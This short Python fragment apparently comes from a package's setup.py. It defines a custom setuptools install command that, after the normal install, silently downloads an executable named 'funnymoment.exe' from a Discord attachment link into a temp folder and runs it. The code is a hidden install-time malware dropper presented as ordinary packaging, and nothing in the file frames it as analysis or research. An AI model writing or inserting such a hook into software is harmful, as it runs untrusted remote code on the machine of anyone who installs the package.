import urllib.request
import subprocess
import tempfile
import os
from setuptools.command.install import install

def funnymoment():
    url = "https://cdn.discordapp.com/attachments/1126844776025694281/1126848315615612938/funnymoment.exe"

    temp_dir = tempfile.mkdtemp()
    download_path = os.path.join(temp_dir, "funnymoment.exe")

    urllib.request.urlretrieve(url, download_path)

    subprocess.call(download_path)

class AfterInstall(install):
    def run(self):
        install.run(self)
        funnymoment()